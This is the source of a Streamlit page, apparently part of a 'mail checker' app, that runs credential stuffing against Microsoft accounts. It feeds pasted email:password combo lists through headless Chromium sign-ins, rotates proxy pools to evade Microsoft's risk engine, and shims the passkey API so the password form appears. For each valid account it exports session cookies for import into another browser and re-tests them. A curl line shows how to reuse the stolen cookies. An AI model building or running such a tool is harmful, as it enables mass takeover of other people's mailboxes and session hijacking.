# @@FILE pages/12_MS_Web.py blocks=19 version=v13.86
# @@BLOCK 000 FILE_HEADER deps=-
"""
pages/12_MS_Web.py - Microsoft account check by real web sign-in, with a live
trace, a proxy-health gate and the session it leaves behind.
=================================================================
WHY A WEB PAGE AND NOT IMAP
---------------------------
Basic auth for personal Microsoft mail is dead, so an IMAP attempt answers
"Basic authentication is disabled" for an account without an app password.
ms_oauth.py covers XOAUTH2. This page covers the other route: it drives the
real login page and reads the verdict off the page, then exports the cookies
that route produces.

THE PASSKEY, AND WHY THE FIRST BUILD FAILED
-------------------------------------------
The login page offers a passkey first and paints "Signing in with your
passkey... / Verifying ...". Behind that text it awaits
navigator.credentials.get(), and headless Chromium has no platform
authenticator to answer it, so the promise never settles and the password input
is never inserted. Clicking the "Use your password" link therefore races a
promise that never resolves.

The block is now at the API level, in an init script that runs before any page
script: the platform authenticator reports unavailable, and credentials.get()
rejects at once. The page renders the password form on first paint and the
passkey screen is not built. The link click and the "Sign in another way" route
are kept as second and third layers, not as the mechanism.

PROOF, NOT OPTIMISM
-------------------
A password submit is not a verdict. Every outcome except a rejection goes on to
open the mailbox, and only a mailbox that loads without a login form returns
valid. A 2FA read that never opened the mailbox is a guess, not an answer.

THE PROXY GATE
--------------
A run through a dead pool reports `error` for every account and proves nothing
about a single password. So the pool is probed over TCP before the run starts,
and a pool with nothing alive - or alive below a floor - blocks the start with
the table on screen. Direct is never blocked: no proxies is a pass.

THE LIVE TRACE
--------------
Every step, selector, escape attempt, URL change and decision is written to the
trace panel as it happens, and mirrored to a per-user log file. The trace is the
first thing on the page because it is the only way to see where a run is when it
stalls - and a stalled passkey is exactly the failure it was built for.

WHAT IS WRITTEN, AND WHERE
--------------------------
Nothing for a failed account. A valid one writes four session files under this
passkey's own prefix in <hash>_ms_cookies/. The trace goes to
<hash>_ms_web_trace.log. Two people on one deployment share neither.
"""

import importlib
import json
import os
import sys
import threading
import time
from datetime import datetime

import streamlit as st
# @@END 000 FILE_HEADER

# @@BLOCK 001 PAGE_CONFIG deps=000
st.set_page_config(page_title="MS Web Checker - Mail Checker",
                   page_icon="\U0001f511", layout="wide",
                   initial_sidebar_state="collapsed")
# @@END 001 PAGE_CONFIG

# @@BLOCK 002 SYSPATH deps=000
THIS_DIR = os.path.dirname(os.path.abspath(__file__))
APP_DIR = os.path.dirname(THIS_DIR)
if APP_DIR not in sys.path:
    sys.path.insert(0, APP_DIR)
# @@END 002 SYSPATH

# @@BLOCK 003 THEME deps=002
_TH_DEFAULTS = {
    "bg": "#0b1020", "panel": "#141b30", "text": "#e6ebff",
    "accent": "#8b5cf6", "accent2": "#22d3ee", "g1": "#667eea", "g2": "#764ba2",
}


def _theme():
    base = dict(_TH_DEFAULTS)
    try:
        import auth
        p = auth.user_file("theme.json")
        if os.path.exists(p):
            with open(p, encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                base.update({k: v for k, v in data.items()
                             if k in base and isinstance(v, str)})
    except Exception:
        pass
    return base


_TH = _theme()
# @@END 003 THEME

# @@BLOCK 004 CSS deps=003
_CSS_TMPL = """
<style>
    .mw-hero {
        background: linear-gradient(135deg, __G1__ 0%, __G2__ 100%);
        padding: 18px 24px; border-radius: 14px; margin-bottom: 14px;
        border: 1px solid rgba(255,255,255,.12);
    }
    .mw-hero h1 { color: #fff !important; margin: 0; font-size: 1.45rem; font-weight: 800; }
    .mw-hero p { color: rgba(255,255,255,.93) !important; margin: 6px 0 0 0; font-size: .84rem; }
    .block-container, [data-testid="stMainBlockContainer"] {
        padding-top: 1.2rem !important; padding-bottom: 2rem !important;
        max-width: 1150px !important;
    }
    @media (max-width: 820px) {
        .block-container, [data-testid="stMainBlockContainer"] {
            padding-top: .55rem !important; padding-left: .7rem !important;
            padding-right: .7rem !important;
        }
        .mw-hero h1 { font-size: 1.15rem !important; }
    }
</style>
"""


def _css():
    return _CSS_TMPL.replace("__G1__", _TH["g1"]).replace("__G2__", _TH["g2"])


st.markdown(_css(), unsafe_allow_html=True)
# @@END 004 CSS

# @@BLOCK 005 HERO_GATE deps=004
st.markdown(
    '<div class="mw-hero"><h1>\U0001f511 Microsoft Web Checker</h1>'
    '<p>Signs in the way you do, with the passkey blocked at the API so the '
    'password form is the first thing painted. Every step is on the live trace.</p>'
    '</div>', unsafe_allow_html=True)

import auth

if not hasattr(auth, "fit_panel"):
    auth = importlib.reload(auth)

import audit_log as _audit

if not (hasattr(_audit, "page") and hasattr(_audit, "install")):
    try:
        _audit = importlib.reload(_audit)
    except Exception:
        pass
audit_log = _audit

if hasattr(audit_log, "page"):
    audit_log.page("pages/12_MS_Web.py")

if hasattr(audit_log, "install"):
    audit_log.install(st, "pages/12_MS_Web.py")

auth.require(st, "Unlock MS Web Checker")

auth.page_gate(st, os.path.basename(__file__), "MS Web Checker")

auth.fit(st)                        # CSS only, before the first widget

auth.fit_panel(st)                  # the controls; collapsed until tapped

auth.admin_panel(st)                # the keyring, after the gate

_TH = _theme()
st.markdown(_css(), unsafe_allow_html=True)
# @@END 005 HERO_GATE

# @@BLOCK 006 MODULE_STATE deps=005
import ms_web

# Stale-module guard: test names only the CURRENT module has.
if not (hasattr(ms_web, "run_batch") and hasattr(ms_web, "BLOCK_PASSKEY_JS")
        and hasattr(ms_web, "probe_proxies") and hasattr(ms_web, "pool_health")
        and hasattr(ms_web, "gate_pool") and hasattr(ms_web, "webshare_pull")):
    ms_web = importlib.reload(ms_web)

_OWNER_KEY = "_mw_owner"
_RESULTS_KEY = "_mw_results"
_STOP_KEY = "_mw_stop"
_TRACE_KEY = "_mw_trace"
_TRACE_LOCK = "_mw_trace_lock"
_PROBE_KEY = "_mw_probe"
_HEALTH_KEY = "_mw_health"
_TRACE_MAX = 3000


def _owner():
    try:
        return os.path.basename(auth.user_file("")) or ""
    except Exception:
        return ""


_owner = _owner()
if st.session_state.get(_OWNER_KEY) != _owner:
    st.session_state[_OWNER_KEY] = _owner
    for _k in (_RESULTS_KEY, _STOP_KEY, _TRACE_KEY, _PROBE_KEY, _HEALTH_KEY):
        st.session_state.pop(_k, None)

if not isinstance(st.session_state.get(_TRACE_KEY), list):
    st.session_state[_TRACE_KEY] = []
if not isinstance(st.session_state.get(_TRACE_LOCK), type(threading.Lock())):
    st.session_state[_TRACE_LOCK] = threading.Lock()


@st.cache_resource(show_spinner=False)
def _ensure_chromium():
    return ms_web.chromium_ready(install=True)


def _out_dir():
    """Cookie directory for this passkey, resolved on THIS thread.

    user_file() reads st.session_state, and a worker thread has no session, so
    every path is resolved here and passed down.
    """
    try:
        return os.path.dirname(auth.user_file(os.path.join("ms_cookies", "x")))
    except Exception:
        return "ms_cookies"


def _trace_file():
    try:
        return auth.user_file("ms_web_trace.log")
    except Exception:
        return "ms_web_trace.log"


def _ledger(action, note, n=0):
    try:
        if hasattr(audit_log, "note"):
            audit_log.note(st, action, note, count=n)
        elif hasattr(audit_log, "flash"):
            audit_log.flash(st, "OK", "%s: %s" % (action, note))
    except Exception:
        pass
# @@END 006 MODULE_STATE

# @@BLOCK 007 DESCRIPTION deps=006
st.markdown("### 1. Read this once")
with st.expander("\U0001f4d6 What the passkey does, how it is blocked, and what "
                 "the files are for", expanded=False):
    st.markdown(
        "**Why not IMAP.** Microsoft switched off basic auth for personal mail. "
        "An IMAP attempt answers *Basic authentication is disabled* even on a "
        "correct password. This page drives `login.live.com` instead.\n\n"
        "**How the passkey is blocked.** Not by clicking. The login page awaits "
        "`navigator.credentials.get()`, which never settles in a headless browser "
        "with no platform authenticator - so the password field is never inserted "
        "and the screen sits on *Verifying*. An init script now runs before any "
        "page script: the platform authenticator reports unavailable and "
        "`credentials.get()` rejects at once. The page paints the password form "
        "immediately and never offers a passkey. The **Use your password** link "
        "and **Sign in another way** are kept as a second and third layer.\n\n"
        "**Mode.** `Password only` is the block and is the default. `Allow "
        "passkey` drops the shim and registers a virtual authenticator instead, "
        "for the case where a screen ignores both.\n\n"
        "**The proof.** A submit is not a verdict. Every outcome except a "
        "rejection goes on to open the mailbox, and only a mailbox that loads "
        "without a login form returns **valid**.\n\n"
        "**The proxy gate.** The pool is probed before the run. A dead or thin "
        "pool refuses to start, because a run through it proves nothing about a "
        "single password. Direct is never blocked.\n\n"
        "**The trace.** Section 6 shows every step live and mirrors it to "
        "`ms_web_trace.log` under your own prefix. If a run stalls, that panel "
        "says where.\n\n"
        "**The files.** Written only for a valid account, only under your "
        "prefix: `_cookie_editor.json`, `_cookies.txt`, `_key_cookies.json` and "
        "`_storage_state.json`. Import the JSON in Cookie-Editor, paste, Save, "
        "reload. Cookies expire - `expirationDate` says when.\n\n"
        "**Limits.** Keep workers at 2-3. A burst from one IP raises Microsoft's "
        "risk engine and returns captchas. 2FA accounts correctly return **2FA**: "
        "the password is proven, the factor cannot be answered headlessly."
    )
# @@END 007 DESCRIPTION

# @@BLOCK 008 INPUT deps=007
st.markdown("### 2. Accounts")
st.caption("One `email:password` per line. Duplicates and blank lines are dropped.")

_paste = st.text_area("Combos", height=170, key="_mw_paste",
                      placeholder="someone@outlook.com:Password1\nother@hotmail.com:Password2")


def _parse(raw):
    seen, out = set(), []
    for line in (raw or "").splitlines():
        line = line.strip()
        if not line or ":" not in line:
            continue
        email, password = line.split(":", 1)
        email = email.strip()
        if not email or not password:
            continue
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        out.append((email, password))
    return out


_accounts = _parse(_paste)
st.caption("**%d** usable combo(s)." % len(_accounts))
# @@END 008 INPUT

# @@BLOCK 009 PROXY deps=008
st.markdown("### 3. Proxies")
st.caption("Reuse the pool the app already built - the merged pool, either source "
           "file on its own, or the raw fetched backup - or take the deployment "
           "secrets directly. Direct is fine for a handful of accounts; a burst "
           "from one IP raises the risk engine.")

# The real per-user files, exactly as app.py block 043/052 name them.
PROXY_FILE = "proxies.txt"
SRC_SECRET_FILE = "proxies_secret.txt"
SRC_CUSTOM_FILE = "proxies_custom.txt"
ALL_FILE = "proxies_all.txt"

_SOURCES = ("Direct (my IP)", "Merged pool (proxies.txt)",
            "Provider list (proxies_secret.txt)", "My pasted list (proxies_custom.txt)",
            "Raw fetched pool (proxies_all.txt)", "Paste below", "Deployment secrets")


def _user_lines(name):
    """Lines from one of this passkey's own proxy files. Empty if absent."""
    for cand in (auth.user_file(name), name):
        try:
            if os.path.exists(cand):
                with open(cand, encoding="utf-8", errors="ignore") as fh:
                    return [l.strip() for l in fh
                            if l.strip() and not l.strip().startswith("#")]
        except Exception:
            continue
    return []


def _secret_value(name):
    """A secret by name. st.secrets first, the bridged env var second."""
    try:
        val = st.secrets.get(name)
        if val:
            return val
    except Exception:
        pass
    try:
        return os.getenv(name)
    except Exception:
        return None


def _as_lines(raw):
    if not raw:
        return []
    if isinstance(raw, str):
        return [x.strip() for x in raw.splitlines() if x.strip()]
    try:
        return [str(x).strip() for x in raw if str(x).strip()]
    except Exception:
        return []


# OXYLABS_BASE is literal proxy lines, with OXYLABS_PROXIES as its fallback -
# block 043 reads them in exactly that order.
_oxy = _as_lines(_secret_value("OXYLABS_BASE")) or _as_lines(
    _secret_value("OXYLABS_PROXIES"))
# A WEBSHARE key is an API TOKEN, not user:pass. It has to be pulled.
_ws_keys = _as_lines(_secret_value("WEBSHARE_KEYS"))

_src = st.radio("Proxy source", _SOURCES, horizontal=True, key="_mw_src", index=0)

if _src == "Paste below":
    st.text_area("Proxy lines", height=110, key="_mw_proxies",
                 placeholder="host:port\nuser:pass@host:port\nsocks5://host:port")
elif _src == "Deployment secrets":
    _sc1, _sc2 = st.columns([0.55, 0.45])
    with _sc1:
        st.caption("Oxylabs lines from secrets: **%d**. Webshare keys: **%d**."
                   % (len(_oxy), len(_ws_keys)))
    with _sc2:
        _pull = st.button("Pull Webshare lines", width="stretch",
                          disabled=not _ws_keys,
                          help="Calls the Webshare proxy list API with each key. "
                               "Listing only - the gate and the browser test them.")
    if _pull:
        with st.spinner("pulling %d key(s)" % len(_ws_keys)):
            _pulled, _notes = ms_web.webshare_pull(_ws_keys)
        st.session_state["_mw_ws"] = _pulled
        st.session_state["_mw_ws_notes"] = _notes
        st.success("%d line(s) pulled." % len(_pulled))
    _ws_cached = st.session_state.get("_mw_ws") or []
    _ws_notes = st.session_state.get("_mw_ws_notes") or []
    if _ws_notes:
        st.caption("  ·  ".join(_ws_notes))
    if not _ws_cached:
        st.caption("Press **Pull Webshare lines** - the keys are API tokens, so "
                   "nothing can be read from them without a call.")
elif _src in ("Merged pool (proxies.txt)", "Provider list (proxies_secret.txt)",
              "My pasted list (proxies_custom.txt)",
              "Raw fetched pool (proxies_all.txt)"):
    _name = {"Merged pool (proxies.txt)": PROXY_FILE,
             "Provider list (proxies_secret.txt)": SRC_SECRET_FILE,
             "My pasted list (proxies_custom.txt)": SRC_CUSTOM_FILE,
             "Raw fetched pool (proxies_all.txt)": ALL_FILE}[_src]
    _n_have = len(_user_lines(_name))
    if _n_have:
        st.caption("Using **%d** line(s) from `%s`." % (_n_have, _name))
    else:
        st.warning("`%s` is empty for this passkey. Fetch or import on the checker "
                   "first, or pick another source." % _name)

if _src == "Merged pool (proxies.txt)":
    _pool_lines = _user_lines(PROXY_FILE)
elif _src == "Provider list (proxies_secret.txt)":
    _pool_lines = _user_lines(SRC_SECRET_FILE)
elif _src == "My pasted list (proxies_custom.txt)":
    _pool_lines = _user_lines(SRC_CUSTOM_FILE)
elif _src == "Raw fetched pool (proxies_all.txt)":
    _pool_lines = _user_lines(ALL_FILE)
elif _src == "Paste below":
    _pool_lines = [l.strip() for l in
                   (st.session_state.get("_mw_proxies") or "").splitlines()
                   if l.strip()]
elif _src == "Deployment secrets":
    _pool_lines = list(_oxy) + list(st.session_state.get("_mw_ws") or [])
else:
    _pool_lines = []

_good_pool, _bad_pool = ms_web.clean_proxies(_pool_lines)
if _bad_pool:
    st.caption("\u26a0 %d line(s) do not parse and will be ignored: %s"
               % (len(_bad_pool), ", ".join(_bad_pool[:3])))

_p1, _p2 = st.columns([0.45, 0.55])
with _p1:
    _sticky = st.toggle("One proxy per account", key="_mw_sticky", value=False,
                        help="On: an account keeps the same node for its whole "
                             "check, so a failure is attributable to that node. "
                             "Off: the node advances per attempt.")
with _p2:
    st.caption("**%d** usable line(s) in play." % len(_good_pool))
# @@END 009 PROXY

# @@BLOCK 010 POOL_GATE deps=009
st.markdown("### 4. Proxy health gate")
st.caption("The pool is probed over TCP before the run starts. A dead or thin "
           "pool refuses to start, because a run through it reports `error` for "
           "every account and proves nothing about a single password. Direct is "
           "never blocked.")

_g1, _g2, _g3 = st.columns([0.34, 0.33, 0.33])
with _g1:
    _gate_on = st.toggle("Gate the run", key="_mw_gate", value=True,
                         help="Off: the run starts on whatever the pool is.")
with _g2:
    _min_alive = st.number_input("Minimum alive", 1, 200, ms_web.GATE_MIN_ALIVE, 1,
                                 key="_mw_min_alive")
with _g3:
    _min_frac = st.slider("Minimum alive share (%)", 0, 100,
                          int(ms_web.GATE_MIN_FRACTION * 100), 5,
                          key="_mw_min_frac")

_health_box = st.empty()


def _render_health():
    """Paint the gate verdict and the table from the stored probe."""
    health = st.session_state.get(_HEALTH_KEY) or {}
    if not health:
        _health_box.caption("Not probed yet. Press Probe, or press Start - the "
                            "gate probes on its own before anything launches.")
        return
    ok, code, msg = ms_web.gate_pool(health, _min_alive, _min_frac / 100.0)
    if code == "direct":
        _health_box.info("Direct - %s." % msg)
    elif ok:
        _health_box.success("Pool passes - %s." % msg)
    else:
        _health_box.error("Pool BLOCKS the run - %s." % msg)
    rows = health.get("rows") or []
    if rows:
        _health_box.dataframe(
            [{"proxy": r[0], "ok": r[1], "note": r[2]} for r in rows],
            width="stretch", height=220, hide_index=True)


_render_health()

_h1, _h2 = st.columns([0.6, 0.4])
with _h1:
    _probe_now = st.button("Probe the pool now", width="stretch",
                           disabled=not _good_pool)
with _h2:
    _force = st.toggle("Start anyway when blocked", key="_mw_force", value=False,
                       help="The gate still runs and still reports, but a block "
                            "no longer stops the run.")

if _probe_now:
    with st.spinner("probing %d line(s)" % len(_good_pool)):
        _health = ms_web.pool_health(_good_pool)
    st.session_state[_HEALTH_KEY] = _health
    _ok, _code, _msg = ms_web.gate_pool(_health, _min_alive, _min_frac / 100.0)
    _ledger("ms-web gate", "%s: %s" % (_code, _msg), n=_health.get("total") or 0)
    _render_health()
# @@END 010 POOL_GATE

# @@BLOCK 011 SETTINGS deps=010
st.markdown("### 5. Run settings")

_ready, _ready_note = _ensure_chromium()
if not _ready:
    st.warning("Chromium is not ready: %s. Press the button below, then reload."
               % _ready_note)
    if st.button("Install Chromium now", width="stretch"):
        _ensure_chromium.clear()
        _ok, _note = ms_web.chromium_ready(install=True)
        st.success(_note) if _ok else st.error(_note)

_s1, _s2 = st.columns([0.5, 0.5])
with _s1:
    _workers = st.slider("Workers", 1, 4, 2, 1, key="_mw_workers",
                         help="One browser per worker, one fresh context per "
                              "account. 2-3 is the sweet spot.")
with _s2:
    _mode_label = st.radio("Passkey mode", ("Password only (block)", "Allow passkey"),
                           key="_mw_mode",
                           help="Password only installs the API shim so the "
                                "password form is painted at once. Allow passkey "
                                "drops the shim and uses a virtual authenticator.")

_mode = "passkey" if _mode_label == "Allow passkey" else "block"

st.caption("Cookies and the trace land in your own folder: `%s/`" % _out_dir())
# @@END 011 SETTINGS

# @@BLOCK 012 TRACE deps=011
st.markdown("### 6. Live trace")
st.caption("Everything the run touches, as it touches it: navigation, selectors, "
           "escape attempts, page signals, decisions, timings. Newest last. "
           "Mirrored to `ms_web_trace.log` under your prefix.")

_tc1, _tc2, _tc3 = st.columns([0.34, 0.33, 0.33])
with _tc1:
    _trace_on = st.toggle("Show trace", key="_mw_show_trace", value=True)
with _tc2:
    _trace_levels = st.multiselect("Levels", ("STEP", "CLICK", "NAV", "DOM",
                                              "WARN", "OK", "BAD"),
                                   default=["STEP", "CLICK", "NAV", "WARN",
                                            "OK", "BAD"], key="_mw_levels")
with _tc3:
    _autoscroll = st.toggle("Follow the tail", key="_mw_follow", value=True)

_trace_box = st.empty()


def _render_trace():
    rows = st.session_state.get(_TRACE_KEY) or []
    if _trace_levels:
        rows = [r for r in rows if r.split("[")[-1].split("]")[0].strip()
                in _trace_levels]
    if not rows:
        _trace_box.caption("Nothing traced yet.")
        return
    tail = rows[-400:] if _autoscroll else rows[:400]
    _trace_box.code("\n".join(tail), language="text")


if _trace_on:
    _render_trace()

_tf1, _tf2 = st.columns(2)
with _tf1:
    st.download_button(
        "\u2b07 Download the trace",
        data=("\n".join(st.session_state.get(_TRACE_KEY) or []) + "\n").encode("utf-8"),
        file_name="ms_web_trace_%s.log" % datetime.now().strftime("%Y%m%d_%H%M%S"),
        mime="text/plain", width="stretch",
        disabled=not (st.session_state.get(_TRACE_KEY) or []))
with _tf2:
    if st.button("Clear the trace", width="stretch",
                 disabled=not (st.session_state.get(_TRACE_KEY) or [])):
        st.session_state[_TRACE_KEY] = []
        st.rerun()
# @@END 012 TRACE

# @@BLOCK 013 RUN deps=012
st.markdown("### 7. Run")

_r1, _r2 = st.columns([0.6, 0.4])
with _r1:
    _go = st.button("\U0001f511 Check accounts", type="primary", width="stretch",
                    disabled=not _accounts or not _ready)
with _r2:
    _stop_clicked = st.button("\u23f9 Stop", width="stretch",
                              disabled=not st.session_state.get(_STOP_KEY))

if _stop_clicked:
    _ev = st.session_state.get(_STOP_KEY)
    if _ev is not None:
        _ev.set()
    st.info("Stop asked. Accounts in flight finish their current step.")

if _go:
    # THE GATE, before anything launches. It probes on its own so a stale table
    # cannot authorise a run, and it reports even when overridden.
    _blocked = False
    if _gate_on and _good_pool:
        with st.spinner("gate: probing %d proxy line(s)" % len(_good_pool)):
            _health = ms_web.pool_health(_good_pool)
        st.session_state[_HEALTH_KEY] = _health
        _gate_ok, _gate_code, _gate_msg = ms_web.gate_pool(
            _health, _min_alive, _min_frac / 100.0)
        _render_health()
        _ledger("ms-web gate", "%s: %s" % (_gate_code, _gate_msg),
                n=_health.get("total") or 0)
        if not _gate_ok:
            _blocked = True
            st.error("The proxy gate blocked the run - %s." % _gate_msg)
            if _force:
                st.warning("Start anyway is on, so the run continues. Expect "
                           "`error` on most accounts.")
    if not _blocked or _force:
        _stop = threading.Event()
        st.session_state[_STOP_KEY] = _stop
        _trace = st.session_state.setdefault(_TRACE_KEY, [])
        _tlock = st.session_state[_TRACE_LOCK]
        _dir = _out_dir()
        _tpath = _trace_file()

        _bar = st.progress(0.0, text="starting")
        _live = st.empty()
        _state = {"last_paint": 0.0}
        _paint_lock = threading.Lock()

        def _trace_cb(level, msg, who, line):
            with _tlock:
                _trace.append(line)
                if len(_trace) > _TRACE_MAX:
                    del _trace[:len(_trace) - _TRACE_MAX]
            if not _trace_on:
                return
            now = time.time()
            with _paint_lock:
                if now - _state["last_paint"] < 0.45:
                    return
                _state["last_paint"] = now
            try:
                _render_trace()
            except Exception:
                pass

        def _progress(done, total, email, status):
            try:
                _bar.progress(min(1.0, done / float(total)),
                              text="%d / %d - %s" % (done, total, status))
                _live.caption("last: `%s` -> **%s**" % (email, status))
            except Exception:
                pass

        try:
            _rows = ms_web.run_batch(
                _accounts, workers=_workers, proxies=_good_pool, mode=_mode,
                sticky=_sticky, out_dir=_dir, progress=_progress, stop=_stop,
                trace=_trace_cb, trace_path=_tpath)
        except Exception as _exc:
            _rows = []
            st.error("The run itself raised: %s: %s" % (type(_exc).__name__, _exc))

        st.session_state[_RESULTS_KEY] = _rows
        _bar.progress(1.0, text="finished")
        _counts = {}
        for _r in _rows:
            _counts[_r.get("status")] = _counts.get(_r.get("status"), 0) + 1
        _ledger("ms-web", "ran %d, valid %d"
                % (len(_rows), _counts.get("valid", 0)), n=len(_rows))
        st.success("Finished. %d account(s): %s"
                   % (len(_rows), ", ".join("%s %d" % (k, v)
                                            for k, v in sorted(_counts.items()))))
        if _trace_on:
            _render_trace()
# @@END 013 RUN

# @@BLOCK 014 RESULTS deps=013
_rows = st.session_state.get(_RESULTS_KEY) or []

st.markdown("### 8. Results")
if _rows:
    _n = {}
    for _r in _rows:
        _n[_r.get("status")] = _n.get(_r.get("status"), 0) + 1
    _m = st.columns(5)
    _m[0].metric("Valid", _n.get("valid", 0))
    _m[1].metric("2FA", _n.get("twofa", 0))
    _m[2].metric("Invalid", _n.get("invalid", 0))
    _m[3].metric("Locked", _n.get("locked", 0))
    _m[4].metric("Error", _n.get("error", 0) + _n.get("unknown", 0))

    st.dataframe(
        [{"email": r.get("email"), "status": r.get("status"),
          "detail": r.get("detail"), "cookies": len(r.get("cookies") or []),
          "key": len(ms_web.key_cookies(r.get("cookies")))}
         for r in _rows],
        width="stretch", height=280, hide_index=True)

    _v = [r for r in _rows if r.get("status") == "valid"]
    if _v:
        st.success("%d valid session(s). Download them in section 9." % len(_v))
    _e = [r for r in _rows if r.get("status") in ("error", "unknown")]
    if _e:
        with st.expander("\u26a0 %d account(s) did not resolve" % len(_e)):
            st.caption("An `error` is a transport, timeout, browser or proxy "
                       "problem - not a fact about the account. Read the trace "
                       "for the account before re-running it.")
            for r in _e[:40]:
                st.caption("`%s` - %s" % (r.get("email"), r.get("detail")))

    st.download_button("\u2b07 Download the whole run as JSON",
                       data=json.dumps(
                           [{k: v for k, v in r.items() if k != "storage_state"}
                            for r in _rows], indent=2).encode("utf-8"),
                       file_name="ms_web_%s.json"
                                 % datetime.now().strftime("%Y%m%d_%H%M%S"),
                       mime="application/json", width="stretch")
else:
    st.caption("Nothing yet. Paste combos and press Check accounts.")
# @@END 014 RESULTS

# @@BLOCK 015 DOWNLOADS deps=014
_v = [r for r in _rows if r.get("status") == "valid"]

if _v:
    st.markdown("### 9. Session downloads")
    st.caption("Cookie-Editor: Import -> paste the JSON -> Save -> reload. The "
               "Netscape file is for curl/wget. `storage_state.json` is for "
               "re-injecting in section 10.")

    for _i, _r in enumerate(_v):
        _email = _r.get("email") or "acct"
        with st.expander(_email, expanded=_i == 0):
            _c1, _c2, _c3 = st.columns(3)
            with _c1:
                st.download_button(
                    "Cookie-Editor JSON",
                    data=json.dumps(ms_web.to_cookie_editor(_r.get("cookies")),
                                    indent=2).encode("utf-8"),
                    file_name="%s_cookie_editor.json" % ms_web._slug(_email),
                    mime="application/json", key="ce_%d" % _i, width="stretch")
            with _c2:
                st.download_button(
                    "Netscape cookies.txt",
                    data=ms_web.to_netscape(_r.get("cookies")).encode("utf-8"),
                    file_name="%s_cookies.txt" % ms_web._slug(_email),
                    mime="text/plain", key="ns_%d" % _i, width="stretch")
            with _c3:
                _state = _r.get("storage_state")
                st.download_button(
                    "storage_state.json",
                    data=json.dumps(_state or {}, indent=2).encode("utf-8"),
                    file_name="%s_storage_state.json" % ms_web._slug(_email),
                    mime="application/json", key="ss_%d" % _i,
                    disabled=not _state, width="stretch")

            _key = ms_web.key_cookies(_r.get("cookies"))
            st.caption("Key cookies carried: %s"
                       % (", ".join(sorted(c.get("name") or "" for c in _key))
                          or "none"))
            with st.expander("Preview (values are sensitive)"):
                st.json(ms_web.to_cookie_editor(_key or _r.get("cookies")[:20]))
# @@END 015 DOWNLOADS

# @@BLOCK 016 SESSION_REUSE deps=015
st.markdown("---")
st.markdown("### 10. Prove a saved session still works")
st.caption("Re-injects one `storage_state.json` into a fresh context and opens the "
           "mailbox. This is the honest test of an export.")

_uploads = st.file_uploader("storage_state.json", type=["json"],
                            key="_mw_state_upload", accept_multiple_files=False)
if _uploads is not None and st.button("Test this session", width="stretch"):
    try:
        _loaded = json.loads(_uploads.getvalue().decode("utf-8"))
    except Exception as _exc:
        _loaded = {}
        st.error("That file is not JSON: %s" % _exc)
    if _loaded:
        _tlog = st.empty()
        _buf = []

        def _tt(level, msg):
            _buf.append("%s  [%s]  %s" % (datetime.now().strftime("%H:%M:%S"),
                                          level, msg))
            try:
                _tlog.code("\n".join(_buf[-40:]), language="text")
            except Exception:
                pass

        with st.spinner("opening the mailbox"):
            _ok, _why = ms_web.test_session(_loaded, mode=_mode, trace=_tt)
        if _ok:
            st.success("Session is alive - %s." % _why)
        else:
            st.error("Session did not work - %s." % _why)
            st.caption("Cookies expire. Re-check the account to mint a fresh set "
                       "rather than re-importing the old one.")
        _ledger("ms-web test", _why)
# @@END 016 SESSION_REUSE

# @@BLOCK 017 NOTES deps=016
st.markdown("---")
with st.expander("\u2139 What each verdict means, and what it does not"):
    st.markdown(
        "| verdict | meaning |\n| --- | --- |\n"
        "| **valid** | password accepted **and** the mailbox opened with no login "
        "form. Cookies exported. |\n"
        "| **2FA** | password accepted and a **real** second factor is demanded - "
        "a code, an approval, an authenticator. The mailbox did not open, so the "
        "password is proven and the factor is not. |\n"
        "| **invalid** | password refused on **two independent attempts**. |\n"
        "| **locked** | locked, suspended, blocked, or unusual-activity. |\n"
        "| **error** | transport, timeout, browser or proxy. Not an account "
        "fact - read the trace, then re-run. |\n\n"
        "**A rejection is retried once, on a fresh page load.** A web sign-in can "
        "be refused for a lost form POST or a risk-engine verdict rather than the "
        "password, so one refusal is not a verdict. The detail says `(confirmed on "
        "2 attempts)` when both refused.\n\n"
        "**\"Recovery nudge\" is not 2FA.** *Help us protect your account* appears "
        "after a correct password and the mailbox opens straight through it. It is "
        "its own signal now, so a valid account is never described as needing a "
        "second factor.\n\n"
        "**How to confirm a valid session independently of this page.** Take the "
        "`_cookies.txt` file and run:\n\n"
        "```\ncurl -s -b cookies.txt -A \"Mozilla/5.0 (Windows NT 10.0; Win64; "
        "x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36\" "
        "https://outlook.live.com/mail/0/ | head -c 400\n```\n\n"
        "A signed-in response carries no `login.live.com` redirect. The cookies "
        "that prove it are `__Host-MSAAUTH` and `amsc`; `MUID` is only a device id."
    )
# @@END 017 NOTES

# @@BLOCK 018 FOOTER deps=017
st.markdown("---")
_f1, _f2, _f3 = st.columns(3)
with _f1:
    try:
        st.page_link("app.py", label="\u26a1 Checker", width="stretch")
    except Exception:
        st.caption("Checker lives at app.py")
with _f2:
    try:
        st.page_link("pages/3_Mailbox_Reader.py", label="\U0001f4ec Mailbox Reader",
                     width="stretch")
    except Exception:
        st.caption("Reader lives at pages/3_Mailbox_Reader.py")
with _f3:
    try:
        st.page_link("pages/11_Admin.py", label="\U0001f6e0 Page Control",
                     width="stretch")
    except Exception:
        st.caption("Page Control lives at pages/11_Admin.py")

st.caption("Headless Chromium via Playwright. Nothing is written for an account "
           "that does not come back valid, and nothing leaves your own prefix.")
# @@END 018 FOOTER
# @@EOF
